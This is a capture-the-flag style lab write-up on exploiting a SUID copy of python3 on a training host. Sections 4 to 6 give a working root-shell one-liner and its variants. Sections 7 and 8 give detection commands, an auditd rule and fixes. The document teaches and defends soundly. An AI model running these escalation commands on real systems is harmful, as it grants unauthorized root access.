# C01 · Station B — SUID Interpreter (`suid-python`) · ★☆☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Previous:** [[C01-Station-A-GTFOBins-find]] · **Next:** [[C01-Station-C-PATH-Hijack]]
> **Host:** `hollow-fileproc-01` · **Target binary:** `/usr/local/bin/suid-python` (SUID root)
> **In one line:** The binary is a copy of `python3` with the SUID bit on — so Python *itself* runs as root, and `-c "anything"` executes as root.

> **Jargon kit — skim this once:**
> - **SUID bit** (`-rws` in `ls -l` where you'd expect `-rwx`) — a flag on an executable file that makes the running process act as the file's **owner** (here, root) instead of the caller (you).
> - **UID / real UID** — the numeric id of the user who launched the process. For you, `1001` (`labuser1`). Printed by `id` as `uid=…`.
> - **EUID / effective UID** — the id the kernel actually checks when you try to read a file or change permissions. The SUID bit starts a process with EUID set to the file's owner (`0` for root). UID stays as you. The point of this whole chapter.
> - **`os.getuid()` / `os.geteuid()`** — Python wrappers that return the real and effective UIDs. We use them to prove EUID is already `0` before doing anything.
> - **`os.setuid(0)`** — ask the kernel to set *both* real UID and EUID to `0`. Only permitted when EUID is already `0` (true for us, thanks to the SUID bit). Pinning both to `0` is what stops bash from "resetting back to the real UID" — there's no other UID left to fall back to.

---

## 1. Mission brief

Intel from Station A pointed at a second SUID oddity on `hollow-fileproc-01`: a renamed copy of `python3` sitting in `/usr/local/bin`. If that's really root's interpreter wearing a disguise, you don't need a clever GTFOBins recipe — you just write Python. Make the interpreter give you root, read `/root/flag.txt`.

---

## 2. Recon

### 2.1 Find the SUID binaries

```bash
labuser1@hollow-fileproc-01:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/suid-find
/usr/local/bin/suid-python          # ← Station B
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
/usr/bin/su
/usr/bin/sudo
/usr/bin/passwd
...
```

| Flag | Meaning |
|---|---|
| `-perm -4000` | "has at least the SUID bit set" (the leading `-` means "at least these bits") |
| `-type f` | regular files only — skip directories and symlinks |
| `2>/dev/null` | drop the "Permission denied" noise from branches you can't read |

The five `/usr/local/bin/*` entries are the five stations of this chapter. `suid-python` is the one that advertises itself as an interpreter.

### 2.2 Confirm it's SUID root — and really Python

```bash
labuser1@hollow-fileproc-01:~$ ls -l /usr/local/bin/suid-python
-rwsr-xr-x 1 root root ... /usr/local/bin/suid-python
```

The **`s`** in the owner-execute slot is the SUID bit. Owner is `root`. Group is `root`. Running this file bumps the process's EUID to `0`.

```bash
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-python --version
Python 3.12.3
```

A rename, not a reimplementation — the Dockerfile literally does `cp /usr/bin/python3 /usr/local/bin/suid-python && chmod 4755`. You have a SUID copy of a scripting interpreter. That is the whole bug.

---

## 3. The flaw

**A SUID bit on a general-purpose interpreter hands root's authority to whatever code the caller supplies.** `suid-python -c "anything"` runs `anything` as root — the interpreter *is* the exploit.

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>suid-python -c '…your code…'"] --> B["<b>kernel</b><br/>SUID bit raises<br/>EUID → 0"]
    B --> C["<b>Python</b> starts<br/>UID=1001, EUID=0"]
    C --> D["<b>os.setuid(0)</b><br/>pins UID to 0 too<br/>(allowed: EUID is 0)"]
    D --> E["<b>os.system('/bin/bash')</b><br/>fork + exec bash"]
    E --> F{"<b>bash startup:</b><br/>UID == EUID ?"}
    F -->|"yes — both 0,<br/>no drop"| G["<b>root shell</b><br/>cat /root/flag.txt"]
    style A fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style F fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — launch the SUID copy, ask it who it is
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-python -c 'import os; print(os.getuid(), os.geteuid())'
1001 0
# Real UID still me (1001). EFFECTIVE UID already root (0) — just from launching the file.

# AFTER — pin UID to 0 and spawn bash
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-python -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@hollow-fileproc-01:/home/labuser1# id
uid=0(root) gid=1001(labuser1) groups=1001(labuser1)
```

The second number in `BEFORE` is the whole game. The Python interpreter in front of you is **already running with root's authority** — the only job left is to cash it in before the process exits.

### Full command

```bash
/usr/local/bin/suid-python -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Piece by piece:

| Token | Meaning |
|---|---|
| `/usr/local/bin/suid-python` | The SUID **copy**. Not `/usr/bin/python3` — the stock one is not SUID and would run as plain `labuser1`. |
| `-c '…'` | Python's "run this one-liner" flag. No script file needed, nothing left on disk. |
| `import os` | The standard-library bindings for operating-system calls — `setuid`, `system`, `geteuid`, `getuid`. |
| `os.setuid(0)` | Set **real UID and EUID both** to `0`. Permitted because EUID is already `0` (from the SUID bit). Once this returns, there's no "other" UID left for a child process to drop back to. |
| `os.system("/bin/bash")` | Fork a child and exec `/bin/bash`. Because UID and EUID are both `0`, bash does not drop privileges on startup. |

### Grab the flag

```bash
root@hollow-fileproc-01:/home/labuser1# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

Flag captured.

---

## 5. Why it works

**One-line mechanic:** running a SUID file makes the process act as root. Python is an interpreter — it runs whatever you type. So a SUID Python acts as root *and* runs whatever you hand it. Root on demand.

Three blocks:

1. **SUID flips EUID, not UID.** On `execve` of a SUID file, the kernel sets the new process's EUID to the file-owner's UID (`0` here) and leaves the real UID alone (`1001`). The kernel's permission checks — "can I open `/root/flag.txt`?", "can I call `setuid(0)`?" — all consult EUID. That's why `os.geteuid()` prints `0` from the very first line.
2. **An interpreter runs whatever its caller supplies.** `find` only runs things that look like `find` actions; `passwd` only touches `/etc/shadow`. A Python interpreter's whole job is to execute arbitrary user code. Put the SUID bit on it and it runs **your** code as root.
3. **`os.setuid(0)` pins UID so bash can't drop.** On startup, bash checks UID against EUID. If they don't match, it "helpfully" resets EUID back down to UID — your root shell silently becomes `labuser1`. Calling `setuid(0)` while EUID is already `0` sets both to `0`; there's no mismatch left, so bash stays root.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | runs `suid-python -c 'import os; os.setuid(0); os.system("/bin/bash")'` |
| 1 | kernel | sees SUID bit → starts Python with UID=1001, EUID=0 |
| 2 | python | runs your string: `os.setuid(0)` sets UID=0 (allowed, EUID is 0) |
| 3 | python | `os.system("/bin/bash")` → fork + exec `/bin/bash` |
| 4 | bash | checks UID vs EUID; both `0`; no privilege drop |
| 5 | you | root prompt → `cat /root/flag.txt` |

---

## 6. Pitfalls

1. **Forgetting `os.setuid(0)` and running plain `bash`.** Without it, UID stays `1001` while EUID is `0`. Bash notices the mismatch and resets EUID down to `1001` on startup — the shell starts but you're back to `labuser1`. Fix: either `os.setuid(0)` first (the clean path, what we did), or `os.system("/bin/bash -p")` — the `-p` flag tells bash **not** to reset EUID. Same gotcha hits [[C01-Station-A-GTFOBins-find]]; see that page's `-p` note.
2. **Running stock `python3` by accident.** Typing `python3 -c '…'` invokes `/usr/bin/python3`, which is **not** SUID. Both UID and EUID stay at `1001` and nothing escalates. Always use the full path `/usr/local/bin/suid-python`.
3. **Trying `LD_PRELOAD` / `LD_LIBRARY_PATH` / `PYTHONPATH`.** When the kernel executes a SUID file, it sets an internal flag called `AT_SECURE=1`. The dynamic loader then **ignores** `LD_PRELOAD` and `LD_LIBRARY_PATH`, and Python's own startup strips `PYTHONPATH` and `PYTHONHOME`. If someone tells you to `LD_PRELOAD=./evil.so suid-python`, they're thinking of a non-SUID case — it is a no-op here. The library-side attack that *does* survive this hardening is a writable library search path baked into the binary, which is [[C01-Station-E-Shared-Object-Hijack]].
4. **Leaving the Python prompt without spawning a shell.** If you launch the interpreter interactively, prove EUID is `0`, then type `exit()` or Ctrl+D, the root privilege dies with the process. Spawn the shell *first*, read the flag *second*, log out *last*.
5. **Groups don't flip.** `id` in the new root bash shows `uid=0(root) gid=1001(labuser1) groups=1001(labuser1)`. That's correct: `setuid(0)` only touches UIDs, not group IDs. You can still read `/root/flag.txt` because its mode `600` is checked against the user (root), not the group. Add `os.setgid(0)` before `os.system(...)` if you want a fully-root shell.

---

## 7. Blue team: detect

### A SUID interpreter is almost never legitimate

```bash
sudo find / -perm -4000 -type f 2>/dev/null \
  | xargs -r file \
  | grep -Ei 'python|perl|ruby|lua|node|bash|php|awk'
```

| Token | Meaning |
|---|---|
| `-perm -4000 -type f` | Every SUID regular file on the box. |
| `xargs -r file` | Run `file(1)` on each hit to print its type. `-r` skips the whole thing when there are zero matches. |
| `grep -Ei 'python\|…'` | Extended regex, case-insensitive. Any match is an instant audit finding. |

### Catch renamed copies of system binaries

```bash
sudo find /usr/local/bin /opt -type f -perm -4000 -printf '%p %s %i\n' 2>/dev/null | sort
```

A SUID file under `/usr/local/bin` whose byte size exactly matches `/usr/bin/python3`, `/usr/bin/perl`, or `/bin/bash` is a plain `cp` — not a package install. Compare with `stat -c '%s' /usr/bin/python3`.

### Runtime: auditd rule for `setuid(0)`

A real IR team watches `setuid(0)` emerging from anything that isn't a short list of system daemons:

```
# /etc/audit/rules.d/suid-interp.rules
-a always,exit -F arch=b64 -S setuid -F a0=0 -F auid>=1000 -F auid!=unset -k root_setuid
```

- `-S setuid -F a0=0` — fire when the first argument to the `setuid` syscall is `0`.
- `-F auid>=1000 -F auid!=unset` — only when a login-session user is behind it. `auid` (the login UID) is pinned by the kernel at login and **survives** `setuid` calls, so `labuser1`'s session keeps `auid=1001` even after EUID flips to `0`. A naive `-F euid>=1000` filter would miss this exploit entirely.
- `-k root_setuid` — tag for triage: `ausearch -k root_setuid`.

A hit from `comm="suid-python"` is the exploit.

---

## 8. Blue team: fix

**Immediate — strip the SUID bit or delete the duplicate.**

```bash
# Option 1 — strip the bit in place (4755 → 0755)
sudo chmod 0755 /usr/local/bin/suid-python

# Option 2 (recommended) — delete the duplicate entirely.
# Nobody needs it; /usr/bin/python3 exists.
sudo rm /usr/local/bin/suid-python
```

**Structural — never put the SUID bit on a general-purpose interpreter.**

- Not `python`, not `perl`, not `ruby`, not `node`, not `bash`. A tiny SUID C wrapper that does *one* thing (and `execve`s a fixed command with a clean environment) is the right way to grant a narrow privilege — the primitive is bounded to the wrapper's logic, not "run anything".
- Prefer a `sudo` rule for one exact command (`labuser1 ALL=NOPASSWD: /usr/sbin/service nginx reload`) over SUID on a general tool.
- If a container really needs a specific kernel capability, grant **the capability** (`cap_net_bind_service`, …) with `setcap` or Docker `--cap-add`, not a SUID interpreter.
- Mount user-writable filesystems `nosuid` (`/home`, `/tmp`) so planted SUID copies there are inert.

---

## 9. What you learned

- **An interpreter is an unbounded privilege primitive.** Station A needed a GTFOBins recipe (`find -exec`); Station B needs none, because the exploit is just "write code". Any `suid-perl`, `suid-ruby`, `suid-node`, `suid-lua`, `suid-php`, or `suid-bash` is the same shape: `setuid(0)` + spawn a shell in that language's dialect.
- **EUID is the capability bit; `setuid(0)` locks it in.** Same `uid`/`euid` model you'll meet in every SUID path — [[C01-Station-A-GTFOBins-find]] (`-exec /bin/sh -p`), [[C01-Station-C-PATH-Hijack]] (shell child inherits EUID), [[C01-Station-E-Shared-Object-Hijack]] (library loaded with EUID=0) — and in the cron-triggered SUID-bash primitive in [[C02-Station-A-Writable-Cron-Script]].
- **Secure-execution mode (`AT_SECURE`) is a real defense — against the wrong attack.** `LD_PRELOAD` and `PYTHONPATH` are neutered for SUID, so beginners who reach for them fail. The attacks that *do* survive are the ones compiled into the binary — a bare command name resolved at runtime ([[C01-Station-C-PATH-Hijack]]) or a writable library search path ([[C01-Station-E-Shared-Object-Hijack]]).
- **Through-line of this chapter:** if you control what root's code *does*, you *are* root. Here you control it by writing it outright. In [[C01-Station-C-PATH-Hijack]] you control which `du` it finds. In [[C01-Station-D-Command-Injection]] you control the string it hands to `/bin/sh`. Different surface, same principle.
- **Blue-team mental model:** every SUID binary is a tiny trusted computing base. The right question is never "is it broken?" — it's "what is the smallest thing this is allowed to do, and does it ever deviate?" Interpreters answer the second half with "literally anything", which is why they fail audit on sight.

---

> Up next: [[C01-Station-C-PATH-Hijack]] — root trusting your `$PATH`.
> Reference: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]] · [[Glossary]]
